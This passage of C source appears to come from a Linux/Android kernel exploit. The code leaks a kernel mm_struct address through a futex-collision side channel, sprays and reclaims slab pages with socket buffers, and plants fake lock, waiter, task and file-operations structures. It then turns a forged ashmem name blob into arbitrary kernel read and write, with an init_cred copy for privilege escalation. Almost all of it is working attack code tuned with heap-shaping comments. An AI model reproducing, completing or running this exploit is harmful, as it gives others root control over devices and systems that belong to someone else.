      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
            fake_w0 + waiter_pi_tree_off);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08, 0);
    }
    put64(p, FAKE_TASK_OFF + FAKE_TASK_TASK_GROUP_OFF, task_group);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_TOP_TASK_OFF, pi_top_task);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_BLOCKED_ON_OFF, 0);

    put64(p, RIGHT_OFF + 0x00, fake_parent);
    put64(p, RIGHT_OFF + 0x08, 0);
    put64(p, RIGHT_OFF + 0x10, 0);

    put64(p, LEFT_OFF + 0x00, fake_parent);
    put64(p, LEFT_OFF + 0x08, 0);
    put64(p, LEFT_OFF + 0x10, 0);

    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
      /* Mode 1 (SELinux): fake_right = base+0x100 = FOPS_TABLE_OFF.
       * rb_erase follows fake_right as a child node; the fops table has
       * kernel pointers at +8/+16 which rb_erase would treat as child
       * nodes → crash. Overwrite the first 24 bytes with a clean leaf
       * node (parent = W0 pi_tree, black; no children). */
      if (pselect_custom_write == 1) {
        uintptr_t w0_pi = fake_w0 + waiter_pi_tree_off;
        put64(p, FOPS_TABLE_OFF + 0x00, w0_pi | 1);
        put64(p, FOPS_TABLE_OFF + 0x08, 0);
        put64(p, FOPS_TABLE_OFF + 0x10, 0);
      }
      if (pselect_custom_write >= 2) {
        fill_init_cred_copy(p, CRED_COPY_OFF);
      }
    }
  }
  /* Also put a copy of the page-relative payload layout at template offset 0.
   * The skb1 linear head buffer is a kmalloc-4k object whose bytes 0..0xe80
   * come from skb_buf[0..0xe80). If the freed base slab page is reused as a
   * kmalloc-4k slab page (order-3 new_slab) before any skb frag allocation
   * takes it, object 0 (at base+0) becomes some skb1's head buffer and now
   * carries fake_lock@0, fops@0x100, fake_w0@0x300, fake_task@0x400. */
  memcpy(skb_buf, skb_buf + LOCK_OFF, LOCK_OFF);
  return 1;
}

uintptr_t prepare_kernel_page(int payload_mode) {
  close_reclaim_sockets();
  release_flood();
  pr_info("prepare: start cleanup of previous attempt ctxs\n");
  /* Release everything the previous attempt left behind. The kept 5/34
   * prepare memfds and the tail fill memfds are still open; their mm_struct
   * objects would otherwise accumulate across attempts (leak) and the old
   * calloc'd arrays were overwritten by prepare_ctxs() without being freed. */
  close_ctx_memfds(&prepare_ctx);
  free_ctx_storage(&prepare_ctx);
  close_ctx_memfds(&spray_ctx);
  free_ctx_storage(&spray_ctx);
  close_ctx_memfds(&pre_ctx);
  free_ctx_storage(&pre_ctx);
  close_ctx_memfds(&post_ctx);
  free_ctx_storage(&post_ctx);
  close_ctx_memfds(&tail_ctx);
  free_ctx_storage(&tail_ctx);
  pr_info("prepare: old ctxs released\n");
  mm_objs_per_slab = ORDER3_SIZE / cfg_mm_struct_sz();
  prepare_ctxs();
  pr_info("prepare: ctxs allocated prep=%zu\n", prepare_ctx.mm_cnt);

  skb_buf = malloc(SKB_SEND_SIZE);
  memset(skb_buf, 0x41, SKB_SEND_SIZE);
  pr_info("prepare: skb_buf allocated\n");

  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    prepare_ctx.childs[i] = clone_child();
    prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
    if ((i & 127) == 127) {
      pr_info("prepare: cloned %zu/%zu\n", i + 1, prepare_ctx.mm_cnt);
    }
  }
  pr_info("prepare: prepare_ctx cloned\n");

  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    spray_ctx.childs[i] = clone_child();
    spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
  }

  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  pr_info("KernelSnitch setup: cpus=%d mm_per_slab=%zu prep=%zu spray=%zu "
          "pre=%zu post=%zu\n",
          cpu_count, mm_objs_per_slab, prepare_ctx.mm_cnt, spray_ctx.mm_cnt,
          pre_ctx.mm_cnt, post_ctx.mm_cnt);
  ks = kernelsnitch_setup(
      cfg_mm_struct_sz(), MM_ORDER, cpu_count, cfg_ksnitch_collisions(),
      getenv("KS_VERBOSE") ? 1 : 0,
      /* mte_enabled=0: verified on yunluo — the collision equations have a
       * unique solution at an untagged address (0xffffff80a74fda00) on the
       * 0x40 grid, so current->mm in the futex key carries no MTE tag. */
      0);
  pr_info("KernelSnitch parameters: threads=%zu collisions=%zu futexes=%zu "
          "identity_step=0x%zx\n",
          ks->thread_cnt, ks->collisions, ks->total_futexes,
          ks->identity_diff);

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.childs[i] = clone_child();
  }
  child_leak = clone_leak_child();
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.childs[i] = clone_child();
  }
  /* Tail fill: mm_struct slab pages allocated right after post_ctx so the
   * 64KB block following the base page is occupied by live mm slab pages
   * (prevents buddy_merge_likely() from queueing base at the free-list tail).
   * Forked before the pre/leak/post memfds are opened; child killed right
   * after opening its /proc/pid/mem so the object stays allocated (full slab)
   * while inherited fd copies are dropped. */
  for (size_t i = 0; i < tail_ctx.mm_cnt; i++) {
    tail_ctx.childs[i] = clone_child();
  }

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
  }
  memfd_leak = open_memfd(child_leak);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
  }
  for (size_t i = 0; i < tail_ctx.mm_cnt; i++) {
    tail_ctx.memfds[i] = open_memfd(tail_ctx.childs[i]);
  }

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    kill_child(pre_ctx.childs[i]);
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    kill_child(post_ctx.childs[i]);
  }
  for (size_t i = 0; i < tail_ctx.mm_cnt; i++) {
    kill_child(tail_ctx.childs[i]);
    tail_ctx.childs[i] = -1;
  }
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    kill_child(spray_ctx.childs[i]);
  }
  SYSCHK(waitpid(child_leak, NULL, 0));
  log_slab_snapshot("after-alloc");

  int collisions_found = (int)kernelsnitch_found_collisions(ks);
  pr_info("KernelSnitch collisions: %s\n",
          collisions_found ? "found" : "not found");
  if (!collisions_found) {
    pr_warning("KernelSnitch collision finding failed\n");
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      kill_child(prepare_ctx.childs[i]);
    }
    cleanup_page_prepare_state();
    return 0;
  }

  kernelsnitch_bruteforce(ks);
  uintptr_t leaked = ks->mm_struct;
  pr_info("KernelSnitch bruteforce: state=%d found=%zu mm_struct=0x%zx\n",
          ks->state, ks->found, leaked);
  last_mm_struct = leaked;
  if (leaked == (uintptr_t)-1) {
    pr_warning("KernelSnitch mm_struct leak failed\n");
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      kill_child(prepare_ctx.childs[i]);
    }
    cleanup_page_prepare_state();
    return 0;
  }

  uintptr_t base = leaked & ~(ORDER3_SIZE - 1);
  if (!prepare_skb_payload(base, payload_mode)) {
    kernelsnitch_cleanup(ks);
    ks = NULL;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
      kill_child(prepare_ctx.childs[i]);
    }
    cleanup_page_prepare_state();
    return 0;
  }

  int sndbuf = (int)cfg_reclaim_sndbuf();
  int n_reclaim_sockets = (int)cfg_reclaim_sockets();
  for (int s = 0; s < n_reclaim_sockets; s++) {
    SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv[s]));
    setsockopt(reclaim_sv[s][0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    int reclaim_flags = fcntl(reclaim_sv[s][0], F_GETFL, 0);
    if (reclaim_flags >= 0) {
      fcntl(reclaim_sv[s][0], F_SETFL, reclaim_flags | O_NONBLOCK);
    }
  }
  int pcp_shaping_sv[2];
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv));

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = skb_buf;
  iov.iov_len = SKB_SEND_SIZE;

  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));

  pin_to_core(CORE);
  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    SYSCHK(close(pre_ctx.memfds[i]));
    pre_ctx.memfds[i] = -1;
  }
  for (size_t i = 0; i < post_ctx.mm_cnt - 1; i++) {
    SYSCHK(close(post_ctx.memfds[i]));
    post_ctx.memfds[i] = -1;
  }
  for (size_t i = 0; i < spray_ctx.mm_cnt; i += mm_objs_per_slab) {
    SYSCHK(close(spray_ctx.memfds[i]));
    spray_ctx.memfds[i] = -1;
  }

  SYSCHK(close(pcp_shaping_sv[0]));
  SYSCHK(close(pcp_shaping_sv[1]));
  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  pr_info("heapspray: closing pre/post/spray memfds done\n");
  /* SLUB only discards an empty slab back to the buddy allocator when the
   * node partial list already holds >= s->min_partial (5) slabs; otherwise
   * the empty base slab stays parked on mm_cachep's partial list and the
   * reclaim skb sends can never take it. Free most prepare_ctx mm objects
   * (each page keeps its last 5 objects alive) so the prepare slabs are
   * unfrozen into the node partial list (>= 5 partial slabs) before
   * close(memfd_leak) frees the last object on the base slab (child_leak). */
  pr_info("heapspray: prepare release start cnt=%zu\n", prepare_ctx.mm_cnt);
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    if ((i % mm_objs_per_slab) < (mm_objs_per_slab - 5)) {
      SYSCHK(close(prepare_ctx.memfds[i]));
      prepare_ctx.memfds[i] = -1;
    }
    /* Always kill the child, even for the kept 5/34 objects: each forked
     * child inherits copies of all previously opened memfds, so a surviving
     * child (e.g. kept child i > j) keeps memfds[j] referenced and prevents
     * mm_struct j from ever being freed. Killing every child drops those
     * inherited copies; only the parent's fd for the kept 5/34 objects stays
     * open, so exactly those objects remain in use (5 per slab page). */
    kill_child(prepare_ctx.childs[i]);
    prepare_ctx.childs[i] = -1;
    if ((i & 63) == 63) {
      pr_info("heapspray: prepare release i=%zu\n", i);
    }
  }
  pr_info("heapspray: partial prepare release done, closing memfd_leak\n");
  log_slab_snapshot("before-leak-close");
  /* Pre-warm kmalloc-4k (skb linear head) and skbuff_head_cache by sending
   * and draining SKB_WARMUP_SEGS segments BEFORE the base page is released.
   * kmalloc-4k slabs are order-3: if the reclaim send had to allocate a new
   * kmalloc-4k slab page it would compete with our order-3 frag allocation
   * for the freshly discarded base page. Use a static buffer so no user
   * mmap/brk page faults disturb the buddy state here. */
  static unsigned char warmup_drain_buf[65536];
  {
    size_t total_got = 0;
    for (int s = 0; s < n_reclaim_sockets; s++) {
      size_t sent_bytes = 0;
      for (int i = 0; i < (int)cfg_skb_warmup_segs(); i++) {
        errno = 0;
        ssize_t sent = sendmsg(reclaim_sv[s][0], &msg, MSG_DONTWAIT);
        if (sent <= 0) {
          if (s == 0) {
            pr_info("heapspray: warmup sock%d send #%d ret=%zd errno=%d\n",
                    s, i, sent, errno);
          }
          break;
        }
        sent_bytes += (size_t)sent;
      }
      size_t got = 0;
      while (got < sent_bytes) {
        ssize_t n = recv(reclaim_sv[s][1], warmup_drain_buf, 65536, 0);
        if (n <= 0) break;
        got += (size_t)n;
      }
      total_got += got;
    }
    pr_info("heapspray: warmup drained %zu bytes\n", total_got);
  }
  log_slab_snapshot("after-warmup");
  SYSCHK(close(memfd_leak));
  memfd_leak = -1;
  pr_info("heapspray: memfd_leak closed, sending reclaim skbs\n");
  int sent_ok = 0, sent_fail = 0;
  for (int s = 0; s < n_reclaim_sockets; s++) {
    for (int i = 0; i < (int)cfg_skb_reclaim_sends(); i++) {
      errno = 0;
      ssize_t sent = sendmsg(reclaim_sv[s][0], &msg, MSG_DONTWAIT);
      if (sent <= 0) {
        if (sent_fail < 8) {
          pr_info("heapspray: reclaim sock%d send #%d ret=%zd errno=%d\n",
                  s, i, sent, errno);
        }
        sent_fail++;
        break;
      }
      sent_ok++;
    }
  }
  pr_info("heapspray: reclaim sends ok=%d fail=%d\n", sent_ok, sent_fail);
  flood_movable_payload(skb_buf);
  pr_info("heapspray: reclaim sends done, ks cleanup\n");
  log_slab_snapshot("after-sends");
  kernelsnitch_cleanup(ks);
  ks = NULL;
  pr_info("heapspray: ks cleanup done\n");

  return base;
}

uintptr_t prepare_good_kernel_page(int payload_mode) {
  int max_attempts = KERNEL_PAGE_SETUP_ATTEMPTS;
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    max_attempts = SLIDE_KERNEL_PAGE_SETUP_ATTEMPTS;
  } else if (payload_mode == PAGE_PAYLOAD_FOPS) {
    max_attempts = env_int_range("FOPS_MAX_ATTEMPTS", 24, 4, 72);
  }
  struct timespec deadline;
  clock_gettime(CLOCK_MONOTONIC, &deadline);
  deadline.tv_sec += 180;
  for (int attempt = 1; attempt <= max_attempts; attempt++) {
    uintptr_t base = prepare_kernel_page(payload_mode);
    if (base) {
      pr_info("prepare_kernel_page ok attempt=%d\n", attempt);
      return base;
    }
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    if (now.tv_sec >= deadline.tv_sec) {
      pr_warning("prepare_kernel_page timeout after %d attempts\n", attempt);
      break;
    }
    pr_warning("prepare_kernel_page retry %d/%d\n", attempt, max_attempts);
  }
  return 0;
}

ssize_t configfs_write_once(int fd, uintptr_t target, const void *data, size_t len) {
  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  put64(blob, CFG_BIN_BUFFER_OFF - ASHMEM_NAME_PREFIX_LEN, target);
  put32(blob, CFG_BIN_BUFFER_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, len);
  put32(blob, CFG_CB_MAX_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  errno = 0;
  int set_ret = try_set_ashmem_name_blob(fd, blob, sizeof(blob));
  int set_errno = errno;
  if (getenv("CFGDBG")) {
    pr_info("cfgdbg fd=%d target=%016llx set_ret=%d set_errno=%d\n",
            fd, (unsigned long long)target, set_ret, set_errno);
  }
  if (set_ret != 0) {
    errno = set_errno;
    return -1;
  }

  errno = 0;
  ssize_t wr = pwrite(fd, data, len, 0);
  if (getenv("CFGDBG")) {
    pr_info("cfgdbg pwrite fd=%d len=%zu ret=%zd errno=%d\n", fd, len, wr, errno);
  }
  return wr;
}

ssize_t configfs_read_once(int fd, uintptr_t target, void *data, size_t len) {
  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  off_t pos = (off_t)(ASHMEM_PREFIX_COUNT - len);
  uintptr_t page = target - (uintptr_t)pos;
  put64(blob, CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN, page);
  put32(blob, CFG_NEEDS_READ_FILL_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  errno = 0;
  int set_ret = try_set_ashmem_name_blob(fd, blob, sizeof(blob));
  int set_errno = errno;
  if (set_ret != 0) {
    errno = set_errno;
    return -1;
  }

  errno = 0;
  ssize_t rd = pread(fd, data, len, pos);
  return rd;
}

int is_kernel_ptr(uintptr_t value) {
  return value >= 0xffff800000000000ULL;
}

int is_direct_ptr(uintptr_t value) {
  return value >= DIRECT_MAP_BASE && value < DIRECT_MAP_END;
}

uint64_t kernel_read64(int fd, uintptr_t target) {
  uint64_t value = 0;
  ssize_t n = kernel_read_data(fd, target, &value, sizeof(value));
  if (n != (ssize_t)sizeof(value)) {
    return 0;
  }
  return value;
}

ssize_t kernel_write_data(int fd, uintptr_t target, const void *data, size_t len) {
  return configfs_write_once(fd, target, data, len);
}

ssize_t kernel_read_data(int fd, uintptr_t target, void *data, size_t len) {
  return configfs_read_once(fd, target, data, len);
}

/* Accessor functions used by fops.c */
uintptr_t pselect_write_value(void) {
  return pselect_custom_value;
}
uintptr_t pselect_write_target(void) {
  return pselect_custom_target;
}
int pselect_custom_write_enabled(void) {
  return pselect_custom_write;
}
int pselect_write_shape(void) {
  return 1;
}
void set_pselect_write(uintptr_t target, uintptr_t value) {
  pselect_custom_target = target;
  pselect_custom_value = value;
  pselect_custom_write = 1;
}

/* Environment variable helpers used by fops.c */
int env_flag(const char *name, int def) {
  char *v = getenv(name);
  if (!v) return def;
  return atoi(v);
}

int env_int_range(const char *name, int def, int min, int max) {
  char *v = getenv(name);
  if (!v) return def;
  int val = (int)strtol(v, NULL, 0);
  if (val < min) return min;
  if (val > max) return max;
  return val;
}

unsigned long env_ulong(const char *name, unsigned long def) {
  char *v = getenv(name);
  if (!v) return def;
  return strtoul(v, NULL, 0);
}

/* Diagnostic: read back the skb data pages (reclaim socket) after the route
 * to see which chainwalk steps touched the payload page.
 * Layout of skb_buf (64 KB, same in both 32 KB chunks):
 *   0x0e80 fake rt_mutex, 0x0f80 fake fops, 0x1180 W0, 0x1280 fake_task. */
void dump_ghostlock_payload(const char *tag) {
  if (!skb_buf) {
    pr_info("PAYDUMP(%s): skb_buf invalid\n", tag);
    return;
  }
  static unsigned char buf[65536];
  int nonzero = 0, short_reads = 0, recv_msgs = 0;
  for (int s = 0; s < RECLAIM_SOCKETS_MAX; s++) {
    if (reclaim_sv[s][1] < 0) continue;
    int fl = fcntl(reclaim_sv[s][1], F_GETFL, 0);
    if (fl >= 0) fcntl(reclaim_sv[s][1], F_SETFL, fl | O_NONBLOCK);
    for (int iter = 0; iter < (int)cfg_skb_reclaim_sends() + 8; iter++) {
      size_t got = 0;
      while (got < sizeof(buf)) {
        ssize_t n = recv(reclaim_sv[s][1], buf + got, sizeof(buf) - got, MSG_DONTWAIT);
        if (n <= 0) break;
        got += (size_t)n;
      }
      if (got == 0) break;
      if (got < sizeof(buf)) {
        short_reads++;
        pr_info("PAYDUMP(%s) s%d #%d short=%zu\n", tag, s, iter, got);
        break;
      }
      recv_msgs++;
      {
        int diffs = 0;
        for (size_t off = 0; off < sizeof(buf); off++) {
          if (buf[off] != skb_buf[off]) {
            if (diffs < 24) {
              size_t q = off & ~(size_t)7;
              pr_info("PAYDUMP(%s) s%d #%d diff@%04zx exp=%02x act=%02x qword=%016llx\n",
                tag, s, iter, off, skb_buf[off], buf[off],
                (unsigned long long)*(uint64_t *)(buf + q));
            }
            diffs++;
          }
        }
        if (diffs) {
          pr_info("PAYDUMP(%s) s%d #%d total_diffs=%d\n", tag, s, iter, diffs);
          nonzero++;
        }
      }
    }
  }
  pr_info("PAYDUMP(%s) done msgs=%d nonzero=%d short=%d base=%016zx fake_lock=%016zx fake_w0=%016zx fake_task=%016zx\n",
          tag, recv_msgs, nonzero, short_reads,
          page_base, fake_lock, fake_w0, fake_task);
}
